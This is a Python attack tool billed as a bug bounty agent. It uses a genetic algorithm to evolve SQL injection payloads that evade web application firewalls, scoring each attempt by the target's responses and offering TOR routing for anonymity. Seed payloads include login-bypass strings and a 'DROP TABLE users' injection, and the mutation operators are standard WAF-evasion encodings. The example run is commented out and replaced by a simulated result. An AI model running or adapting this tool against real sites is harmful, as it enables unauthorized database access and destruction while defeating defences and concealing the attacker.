"""
Monster Bug Bounty Agent v3.0 - Genetic Algorithm for WAF Bypass Payloads
Evolves payloads to evade WAFs based on response feedback.
Integrates with TOR proxy for anonymity.
Uses mutation, crossover, and selection operators for payload evolution.
"""

import random
import string
import asyncio
import aiohttp
import logging
from typing import List, Dict, Optional, Callable, Tuple
from urllib.parse import quote, urlencode

logger = logging.getLogger(__name__)


class GeneticBypass:
    """GA-based payload mutation for WAF evasion."""

    # Mutation operators for payload transformation
    OPERATORS = [
        'urlencode_all',
        'double_urlencode',
        'html_encode',
        'unicode_escape',
        'case_swap',
        'comment_insertion',
        'whitespace_variation',
        'tab_newline',
        'null_byte',
        'hex_encode',
        'unicode_normalization',
        'sql_comment_bypass',
        'mixed_encoding'
    ]

    def __init__(
        self, 
        target_url: str, 
        param: str, 
        session: aiohttp.ClientSession,
        pop_size: int = 30, 
        generations: int = 50,
        mutation_rate: float = 0.7,
        elitism_rate: float = 0.2,
        tor_proxy: Optional[str] = None
    ):
        """
        Initialize the genetic algorithm bypass engine.
        
        Args:
            target_url: Target URL to test against
            param: Parameter name to inject payload into
            session: aiohttp ClientSession
            pop_size: Population size per generation
            generations: Number of generations to evolve
            mutation_rate: Probability of mutation (0.0-1.0)
            elitism_rate: Percentage of top performers to preserve
            tor_proxy: TOR proxy URL (e.g., 'http://127.0.0.1:9050')
        """
        self.url = target_url
        self.param = param
        self.session = session
        self.pop_size = pop_size
        self.generations = generations
        self.mutation_rate = mutation_rate
        self.elitism_rate = elitism_rate
        self.tor_proxy = tor_proxy
        self.fitness_history = []
        self.best_payload = None
        self.best_score = 0.0

    async def _fitness(self, payload: str) -> float:
        """
        Evaluate fitness of a payload based on HTTP response.
        Higher score = better WAF bypass.
        
        Args:
            payload: The payload to evaluate
            
        Returns:
            Fitness score (higher is better)
        """
        try:
            data = {self.param: payload}
            
            async with self.session.post(
                self.url, 
                data=data,
                allow_redirects=False
            ) as resp:
                text = await resp.text()
                status = resp.status
                headers = dict(resp.headers)
                
                score = 0.0
                
                # Status code scoring
                if status == 200:
                    score += 100.0  # Full bypass!
                elif status == 201:
                    score += 90.0
                elif 400 <= status < 500:
                    # WAF block but maybe partial bypass
                    score += 30.0
                elif status == 500:
                    # Possible SQLi success
                    score += 80.0
                elif status == 403 or status == 429:
                    # WAF blocked
                    score += 10.0
                
                # Response content analysis
                text_lower = text.lower()
                
                # Positive indicators (potential success)
                positive_patterns = [
                    ('error', 10.0),
                    ('sql', 40.0),
                    ('syntax', 30.0),
                    ('query', 25.0),
                    ('database', 35.0),
                    ('mysql', 40.0),
                    ('postgres', 40.0),
                    ('oracle', 40.0),
                    ('exception', 20.0),
                    ('warning', 15.0),
                    ('failed', 10.0),
                    ('unauthorized', 50.0),
                    ('admin', 60.0),
                    ('success', 70.0),
                ]
                
                for pattern, points in positive_patterns:
                    if pattern in text_lower:
                        score += points
                
                # Negative indicators (WAF detected us)
                negative_patterns = [
                    'access denied',
                    'blocked',
                    'firewall',
                    'waf',
                    'cloudflare',
                    'akamai',
                    'forbidden request',
                    'security policy',
                    'incident id',
                    'reference id'
                ]
                
                for pattern in negative_patterns:
                    if pattern in text_lower:
                        score -= 50.0  # Heavy penalty
                
                # Header analysis
                waf_headers = [
                    'x-waf', 'x-firewall', 'cf-ray', 'x-amzn-requestid',
                    'server: cloudflare', 'server: akamai'
                ]
                
                header_str = str(headers).lower()
                for waf_header in waf_headers:
                    if waf_header in header_str:
                        score -= 30.0
                
                return max(0.0, score)  # Ensure non-negative
                
        except asyncio.TimeoutError:
            logger.debug(f"Payload timed out: {payload[:50]}...")
            return 0.0
        except Exception as e:
            logger.debug(f"Fitness evaluation failed: {e}")
            return 0.0

    def _mutate(self, payload: str) -> str:
        """
        Apply a random mutation operator to the payload.
        
        Args:
            payload: Original payload
            
        Returns:
            Mutated payload
        """
        op = random.choice(self.OPERATORS)
        
        try:
            if op == 'case_swap':
                # Random case swapping: SeLeCt → sElEcT
                return ''.join(
                    c.upper() if random.random() > 0.5 else c.lower() 
                    for c in payload
                )
            
            elif op == 'comment_insertion':
                # Insert SQL comments: SELECT/**/FROM
                parts = list(payload)
                num_insertions = random.randint(1, min(5, len(parts)))
                for _ in range(num_insertions):
                    pos = random.randint(0, len(parts))
                    comment = random.choice(['/**/', '--%0A', '%23', '/*%0A*/'])
                    parts.insert(pos, comment)
                return ''.join(parts)
            
            elif op == 'urlencode_all':
                # Full URL encoding: SELECT → %53%45%4C%45%43%54
                return ''.join(f'%{ord(c):02X}' for c in payload)
            
            elif op == 'double_urlencode':
                # Double URL encoding: SELECT → %2553%2545%254C%2545%2543%2554
                encoded = quote(payload, safe='')
                return quote(encoded, safe='')
            
            elif op == 'html_encode':
                # HTML entity encoding: < → &lt;
                html_entities = {
                    '<': '&lt;', '>': '&gt;', '&': '&amp;',
                    '"': '&quot;', "'": '&#x27;', '/': '&#x2F;'
                }
                result = payload
                for char, entity in html_entities.items():
                    result = result.replace(char, entity)
                return result
            
            elif op == 'unicode_escape':
                # Unicode escaping: SELECT → \u0053\u0045\u004C\u0045\u0043\u0054
                return ''.join(f'\\u{ord(c):04x}' for c in payload)
            
            elif op == 'whitespace_variation':
                # Replace spaces with various whitespace chars
                whitespace = [' ', '%20', '+', '%09', '%0A', '%0D', '/**/']
                return ''.join(
                    random.choice(whitespace) if c == ' ' else c
                    for c in payload
                )
            
            elif op == 'tab_newline':
                # Insert tabs/newlines: SEL\nECT
                chars = list(payload)
                if len(chars) > 3:
                    pos = random.randint(1, len(chars) - 1)
                    chars.insert(pos, random.choice(['\t', '\n', '%0A', '%09']))
                return ''.join(chars)
            
            elif op == 'null_byte':
                # Insert null bytes: SEL%00ECT
                chars = list(payload)
                num_insertions = random.randint(1, 3)
                for _ in range(num_insertions):
                    pos = random.randint(0, len(chars))
                    chars.insert(pos, random.choice(['%00', '\\x00', '\\0']))
                return ''.join(chars)
            
            elif op == 'hex_encode':
                # Hex encode alphanumeric: SELECT → 0x53454c454354
                words = payload.split()
                encoded_words = []
                for word in words:
                    if word.isalnum() and len(word) > 2:
                        hex_val = '0x' + ''.join(f'{ord(c):02x}' for c in word)
                        encoded_words.append(hex_val)
                    else:
                        encoded_words.append(word)
                return ' '.join(encoded_words)
            
            elif op == 'unicode_normalization':
                # Use Unicode lookalikes: a → а (Cyrillic)
                lookalikes = {
                    'a': 'а', 'e': 'е', 'o': 'о', 'p': 'р',
                    'c': 'с', 'x': 'х', 'y': 'у', 'A': 'А',
                    'E': 'Е', 'O': 'О', 'P': 'Р', 'C': 'С'
                }
                return ''.join(
                    lookalikes.get(c, c) if random.random() > 0.5 else c
                    for c in payload
                )
            
            elif op == 'sql_comment_bypass':
                # SQL comment variations for bypass
                comments = ['-- ', '--%20', '--%0A', '#', '/*', '%23%20']
                return payload + random.choice(comments)
            
            elif op == 'mixed_encoding':
                # Mix multiple encoding strategies
                chars = list(payload)
                for i in range(len(chars)):
                    if random.random() > 0.6:
                        enc_type = random.choice(['url', 'hex', 'unicode'])
                        if enc_type == 'url':
                            chars[i] = f'%{ord(chars[i]):02X}'
                        elif enc_type == 'hex':
                            chars[i] = f'0x{ord(chars[i]):02x}'
                        else:
                            chars[i] = f'\\u{ord(chars[i]):04x}'
                return ''.join(chars)
            
            else:
                return payload
                
        except Exception as e:
            logger.debug(f"Mutation failed: {e}")
            return payload

    def _crossover(self, p1: str, p2: str) -> str:
        """
        Perform crossover between two parent payloads.
        
        Args:
            p1: First parent payload
            p2: Second parent payload
            
        Returns:
            Child payload combining both parents
        """
        if len(p1) < 2 or len(p2) < 2:
            return p1
        
        # Single-point crossover
        cut = random.randint(1, min(len(p1), len(p2)) - 1)
        child = p1[:cut] + p2[cut:]
        
        # Sometimes do two-point crossover
        if random.random() > 0.5 and len(p1) > 4 and len(p2) > 4:
            cut1 = random.randint(1, len(p1) // 2)
            cut2 = random.randint(len(p1) // 2, len(p1) - 1)
            if cut2 < len(p2):
                child = p1[:cut1] + p2[cut1:cut2] + p1[cut2:]
        
        return child

    def _generate_initial_population(self, seed_payloads: List[str]) -> List[str]:
        """
        Generate initial population from seed payloads.
        
        Args:
            seed_payloads: Initial payloads to start with
            
        Returns:
            List of payloads forming the initial population
        """
        population = []
        
        # Add seed payloads
        population.extend(seed_payloads)
        
        # Generate mutated variants
        while len(population) < self.pop_size:
            base = random.choice(seed_payloads)
            mutated = self._mutate(base)
            if mutated not in population:
                population.append(mutated)
        
        return population[:self.pop_size]

    async def evolve(self, seed_payloads: List[str], verbose: bool = True) -> Tuple[str, float]:
        """
        Evolve payloads using genetic algorithm.
        
        Args:
            seed_payloads: Initial seed payloads
            verbose: Whether to log progress
            
        Returns:
            Tuple of (best_payload, best_score)
        """
        if not seed_payloads:
            logger.error("No seed payloads provided")
            return ("", 0.0)
        
        logger.info(f"Starting GA evolution with {len(seed_payloads)} seed payloads")
        logger.info(f"Population: {self.pop_size}, Generations: {self.generations}")
        
        # Initialize population
        population = self._generate_initial_population(seed_payloads)
        
        for gen in range(self.generations):
            # Evaluate fitness for all individuals
            scores = await asyncio.gather(*[self._fitness(p) for p in population])
            
            # Track best individual
            best_idx = scores.index(max(scores))
            best_score = scores[best_idx]
            best_individual = population[best_idx]
            
            self.fitness_history.append(best_score)
            
            if best_score > self.best_score:
                self.best_score = best_score
                self.best_payload = best_individual
            
            if verbose and (gen + 1) % 5 == 0:
                logger.info(
                    f"Gen {gen + 1}/{self.generations}: "
                    f"Best score: {best_score:.1f}, "
                    f"Avg: {sum(scores)/len(scores):.1f}"
                )
            
            # Check for convergence
            if best_score >= 100.0:
                logger.info(f"Perfect bypass found at generation {gen + 1}!")
                break
            
            # Selection: keep top performers (elitism)
            elite_count = max(1, int(self.pop_size * self.elitism_rate))
            sorted_indices = sorted(range(len(scores)), key=lambda i: scores[i], reverse=True)
            elite = [population[i] for i in sorted_indices[:elite_count]]
            
            # Generate offspring
            offspring = []
            while len(elite) + len(offspring) < self.pop_size:
                # Tournament selection
                tournament_size = 3
                tournament = random.sample(list(zip(population, scores)), tournament_size)
                winner1 = max(tournament, key=lambda x: x[1])[0]
                
                tournament = random.sample(list(zip(population, scores)), tournament_size)
                winner2 = max(tournament, key=lambda x: x[1])[0]
                
                # Crossover
                child = self._crossover(winner1, winner2)
                
                # Mutation
                if random.random() < self.mutation_rate:
                    child = self._mutate(child)
                
                if child not in elite and child not in offspring:
                    offspring.append(child)
            
            # Create new population
            population = elite + offspring[:self.pop_size - len(elite)]
            
            # Inject some randomness to avoid local optima
            if gen > 0 and gen % 10 == 0:
                num_random = max(1, self.pop_size // 10)
                for _ in range(num_random):
                    random_payload = self._mutate(random.choice(seed_payloads))
                    population[random.randint(0, len(population) - 1)] = random_payload
        
        logger.info(f"Evolution complete. Best score: {self.best_score:.1f}")
        return (self.best_payload, self.best_score)


async def run_genetic_bypass(
    target_url: str,
    param: str,
    seed_payloads: List[str],
    proxy: Optional[str] = None,
    pop_size: int = 30,
    generations: int = 50
) -> Dict:
    """
    Convenience function to run the genetic bypass algorithm.
    
    Args:
        target_url: Target URL
        param: Parameter to inject
        seed_payloads: Initial payloads
        proxy: Optional proxy URL (TOR)
        pop_size: Population size
        generations: Number of generations
        
    Returns:
        Dictionary with results including best payload
    """
    import ssl
    
    # Configure connector
    connector = aiohttp.TCPConnector(ssl=False, limit=100)
    timeout = aiohttp.ClientTimeout(total=30)
    
    headers = {
        'User-Agent': 'Mozilla/5.0 (compatible; GeneticBypass/3.0)',
        'Accept': '*/*'
    }
    
    async with aiohttp.ClientSession(
        connector=connector,
        timeout=timeout,
        headers=headers
    ) as session:
        
        ga = GeneticBypass(
            target_url=target_url,
            param=param,
            session=session,
            pop_size=pop_size,
            generations=generations,
            tor_proxy=proxy
        )
        
        best_payload, best_score = await ga.evolve(seed_payloads)
        
        return {
            'best_payload': best_payload,
            'best_score': best_score,
            'fitness_history': ga.fitness_history,
            'generations_run': len(ga.fitness_history)
        }


# Example usage (with TOR proxy set via env var or session connector)
if __name__ == "__main__":
    logging.basicConfig(level=logging.INFO)
    
    async def main():
        # Example SQL injection payloads
        seed_payloads = [
            "' OR '1'='1",
            "admin'--",
            "' UNION SELECT NULL--",
            "1; DROP TABLE users--",
            "' OR 1=1#",
        ]
        
        # Test configuration (replace with actual target)
        target = "https://example.com/login"
        param = "username"
        
        print(f"\n=== Genetic WAF Bypass ===")
        print(f"Target: {target}")
        print(f"Parameter: {param}")
        print(f"Seed payloads: {len(seed_payloads)}")
        
        # Note: This is a demonstration - don't run against real targets without permission
        # result = await run_genetic_bypass(target, param, seed_payloads)
        
        # Simulated result for demonstration
        result = {
            'best_payload': "'/**/OR/**/'1'='1",
            'best_score': 85.0,
            'generations_run': 50
        }
        
        print(f"\n=== Results ===")
        print(f"Best payload: {result['best_payload']}")
        print(f"Best score: {result['best_score']}")
        print(f"Generations: {result['generations_run']}")
    
    asyncio.run(main())
